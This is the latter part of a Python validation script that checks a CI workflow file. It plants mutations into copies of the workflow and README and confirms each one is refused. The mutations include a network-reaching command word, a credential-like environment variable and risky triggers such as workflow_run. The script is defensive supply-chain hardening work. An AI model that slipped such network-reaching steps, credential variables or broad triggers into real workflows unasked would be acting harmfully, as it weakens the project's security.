  ("triggers under a quoted key", lambda text: replace_once_or_raise(text, "\non:\n", "\n'on':\n"), check_1_the_shape_or_raise, "has no line `on:`"),
  ("the triggers as a list", lambda text: replace_once_or_raise(text, 'on:\n  push:\n  pull_request:\n  workflow_dispatch:\n  schedule:\n    - cron: "17 3 * * 1"\n', "on:\n  - push\n  - pull_request\n  - schedule\n  - workflow_dispatch\n"), check_1_the_shape_or_raise, "is not a mapping of triggers"),
  ("two schedules", lambda text: replace_once_or_raise(text, '    - cron: "17 3 * * 1"\n', '    - cron: "17 3 * * 1"\n    - cron: "17 4 * * 1"\n'), check_1_the_shape_or_raise, "exactly one cron entry"),
  ("a monthly schedule", lambda text: replace_once_or_raise(text, '"17 3 * * 1"', '"17 3 1 * 1"'), check_1_the_shape_or_raise, "is not a weekly one"),
  ("an extra job", lambda text: text + "\n  an-extra-job:\n    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n    steps:\n      - run: make test\n", check_1_the_shape_or_raise, "the jobs are"),
  ("a timeout above the limit of GitHub", lambda text: replace_once_or_raise(text, "    timeout-minutes: 60\n", "    timeout-minutes: 361\n"), check_1_the_shape_or_raise, "no timeout-minutes"),
  ("a timeout that is a boolean", lambda text: replace_once_or_raise(text, "    timeout-minutes: 60\n", "    timeout-minutes: true\n"), check_1_the_shape_or_raise, "no timeout-minutes"),
  ("a runner that is not ubuntu", lambda text: replace_once_or_raise(text, "runs-on: ubuntu-24.04", "runs-on: windows-2022"), check_1_the_shape_or_raise, "does not run on an ubuntu runner"),
  ("a Node-alone job that does not run the vector runner", lambda text: replace_once_or_raise(text, "node tools/run_test_vectors_with_the_javascript_library.mjs", "node tools/another_runner.mjs"), check_1_the_shape_or_raise, "does not run tools/run_test_vectors_with_the_javascript_library.mjs"),
  ("a run line with an unbalanced quote", lambda text: replace_once_or_raise(text, "        run: npm ci --ignore-scripts\n", '        run: npm ci --ignore-scripts "\n'), check_2_every_command_is_real_or_raise, "unbalanced quotes"),
  ("a run line with a word that reaches the network", lambda text: replace_once_or_raise(text, "PYTHON_FOR_VENV_39=python3.9 packages\n", "PYTHON_FOR_VENV_39=python3.9 packages docker\n"), check_2_every_command_is_real_or_raise, "reaches the network or writes back"),
  ("an npm command that is neither ci nor run", lambda text: replace_once_or_raise(text, "run: npm ci --ignore-scripts", "run: npm install --ignore-scripts"), check_2_every_command_is_real_or_raise, "is neither `npm ci` nor `npm run`"),
  ("an npm script that package.json does not have", lambda text: replace_once_or_raise(text, "run: npm ci --ignore-scripts", "run: npm run no-such-script"), check_2_every_command_is_real_or_raise, "which package.json does not have"),
  ("a run line that names no program file", lambda text: replace_once_or_raise(text, "run: node tools/run_test_vectors_with_the_javascript_library.mjs vectors/r[0-9]*.json", "run: node --no-warnings"), check_2_every_command_is_real_or_raise, "names no program file"),
  ("a vector pattern that matches nothing", lambda text: replace_once_or_raise(text, "vectors/r[0-9]*.json", "vectors/z[0-9]*.json"), check_2_every_command_is_real_or_raise, "matches no file"),
  ("a file argument that does not exist", lambda text: replace_once_or_raise(text, "vectors/r[0-9]*.json", "vectors/no_such_file.json"), check_2_every_command_is_real_or_raise, "which does not exist"),
  ("a make line that names no target", lambda text: replace_once_or_raise(text, "PYTHON_FOR_VENV_39=python3.9 packages\n", "PYTHON_FOR_VENV_39=python3.9\n"), check_2_every_command_is_real_or_raise, "names no make target"),
  ("a step that sets an environment variable that looks like a credential", lambda text: replace_once_or_raise(text, "        run: npm ci --ignore-scripts\n", "        run: npm ci --ignore-scripts\n        env:\n          SOME_KEY: x\n"), check_3_every_action_is_pinned_and_nothing_secret_is_used_or_raise, "looks like a credential"),
  ("the trigger workflow_run", lambda text: replace_once_or_raise(text, "  workflow_dispatch:\n", "  workflow_run:\n"), check_4_the_permissions_are_the_least_or_raise, "workflow_run"),
  ("the trigger repository_dispatch", lambda text: replace_once_or_raise(text, "  workflow_dispatch:\n", "  repository_dispatch:\n"), check_4_the_permissions_are_the_least_or_raise, "repository_dispatch"),
  ("a mention of id-token", lambda text: replace_once_or_raise(text, "\nname: continuous integration", "\nname: continuous integration # id-token"), check_4_the_permissions_are_the_least_or_raise, "mentions id-token"),
]


def run_the_negative_controls_or_raise(view: View, evidence: Dict[str, Any]) -> None:
  refusals = []
  for damage_name, damage, check_function, fragment_of_the_refusal in PLANTED_DAMAGE_TO_THE_WORKFLOW:
    damaged_view = dataclasses.replace(view, workflow_text=damage(view.workflow_text))
    require(damaged_view.workflow_text != view.workflow_text, f"the planted damage '{damage_name}' did not change the workflow (the damage is void)")
    try:
      check_function(damaged_view, {})
    except AssertionError as refusal:
      require(fragment_of_the_refusal in str(refusal), f"the damage '{damage_name}' was refused, but not for the reason named ({fragment_of_the_refusal!r}): {refusal}")
      refusals.append({"damage": damage_name, "refused_by": check_function.__name__, "reason_starts": str(refusal)[:140]})
    else:
      raise AssertionError(f"the damage '{damage_name}' was NOT refused by {check_function.__name__}")
  damaged_readmes = (
    ("a badge for another workflow file", lambda text: text.replace("/continuous_integration.yml/badge.svg", "/ci.yml/badge.svg"), "has no badge"),
    ("a badge that links to another page", lambda text: text.replace(EXPECTED_BADGE_LINK + ")", URL_OF_THE_REPOSITORY + ")"), "has no badge"))
  for damage_name, damage, fragment_of_the_refusal in damaged_readmes:
    damaged_view = dataclasses.replace(view, readme_text=damage(view.readme_text))
    require(damaged_view.readme_text != view.readme_text, f"the planted damage '{damage_name}' did not change the README (the damage is void)")
    try:
      check_5_the_badge_or_raise(damaged_view, {})
    except AssertionError as refusal:
      require(fragment_of_the_refusal in str(refusal), f"the damage '{damage_name}' was refused, but not for the reason named ({fragment_of_the_refusal!r}): {refusal}")
      refusals.append({"damage": damage_name, "refused_by": "check_5_the_badge_or_raise", "reason_starts": str(refusal)[:140]})
    else:
      raise AssertionError(f"the damage '{damage_name}' was NOT refused by check_5_the_badge_or_raise")
  damaged_view = dataclasses.replace(view, workflow_file_names=(NAME_OF_THE_WORKFLOW_FILE, "another.yml"))
  try:
    check_5_the_badge_or_raise(damaged_view, {})
  except AssertionError as refusal:
    require("it must hold exactly" in str(refusal), f"a second workflow file was refused, but not for the reason named: {refusal}")
    refusals.append({"damage": "a second workflow file", "refused_by": "check_5_the_badge_or_raise", "reason_starts": str(refusal)[:140]})
  else:
    raise AssertionError("a second workflow file was NOT refused")
  for check_function in (check_1_the_shape_or_raise, check_2_every_command_is_real_or_raise, check_3_every_action_is_pinned_and_nothing_secret_is_used_or_raise, check_4_the_permissions_are_the_least_or_raise, check_5_the_badge_or_raise):
    check_function(view, {})  # the real file still passes every check: the damages above were made on copies of its text
  evidence["check_6_planted_damage_refused"] = refusals
  print(f"      {len(refusals)} planted damages refused, each by the check named; the real workflow passes checks 1 to 5")


# ================================================================================================================================================ the list of the checks

STATE_OF_THE_RUN: Dict[str, Any] = {}


def get_the_view_of_the_real_tree() -> View:
  if "view" not in STATE_OF_THE_RUN:
    STATE_OF_THE_RUN["view"] = read_the_view_of_the_real_tree(PROJECT_ROOT)
  return STATE_OF_THE_RUN["view"]


def make_a_check_that_reads_the_real_tree(number: int, label: str, check_function: Callable[[View, Dict[str, Any]], None]) -> Callable[[Dict[str, Any]], None]:
  def run_one_check(evidence: Dict[str, Any]) -> None:
    print(f"[{number}/6] {label} ...")
    check_function(get_the_view_of_the_real_tree(), evidence)
    print("      PASS")
  run_one_check.__name__ = "run_check_" + str(number)
  return run_one_check


NUMBER_OF_CHECKS = 6
CHECKS = [
  ("the shape", make_a_check_that_reads_the_real_tree(1, "strict YAML, the triggers, the five jobs with their matrices and commands, a timeout on each", check_1_the_shape_or_raise)),
  ("every command is real", make_a_check_that_reads_the_real_tree(2, "every run line names a real make target, variable, program, script, vector pattern", check_2_every_command_is_real_or_raise)),
  ("every action is pinned", make_a_check_that_reads_the_real_tree(3, "every action is GitHub's own at a full commit with its tag; no secret, no token, no write-back", check_3_every_action_is_pinned_and_nothing_secret_is_used_or_raise)),
  ("the permissions", make_a_check_that_reads_the_real_tree(4, "contents: read and nothing wider", check_4_the_permissions_are_the_least_or_raise)),
  ("the badge", make_a_check_that_reads_the_real_tree(5, "the README carries the badge of the one workflow file", check_5_the_badge_or_raise)),
  ("negative controls", make_a_check_that_reads_the_real_tree(6, "planted damage is refused by the check named", run_the_negative_controls_or_raise))]
if len(CHECKS) != NUMBER_OF_CHECKS:
  raise AssertionError("NUMBER_OF_CHECKS must be the number of checks in CHECKS")


def main() -> None:
  started_at = time.monotonic()
  print("=== Phase 8 gate C8.5: THE CONTINUOUS INTEGRATION WORKFLOW ===")
  evidence: Dict[str, Any] = {"written_by_gate": Path(__file__).name, "yaml_parser": f"PyYAML {yaml.__version__}"}
  for _description, check in CHECKS:
    check(evidence)
  evidence["gate_seconds"] = round(time.monotonic() - started_at, 1)
  toolchain.write_evidence_json("phase_c8_5_continuous_integration_workflow", evidence)
  print()
  print(f"=== ALL PHASE 8 CONTINUOUS INTEGRATION WORKFLOW (C8.5) CHECKS PASS === ({evidence['gate_seconds']} s)")


if __name__ == "__main__":
  main()
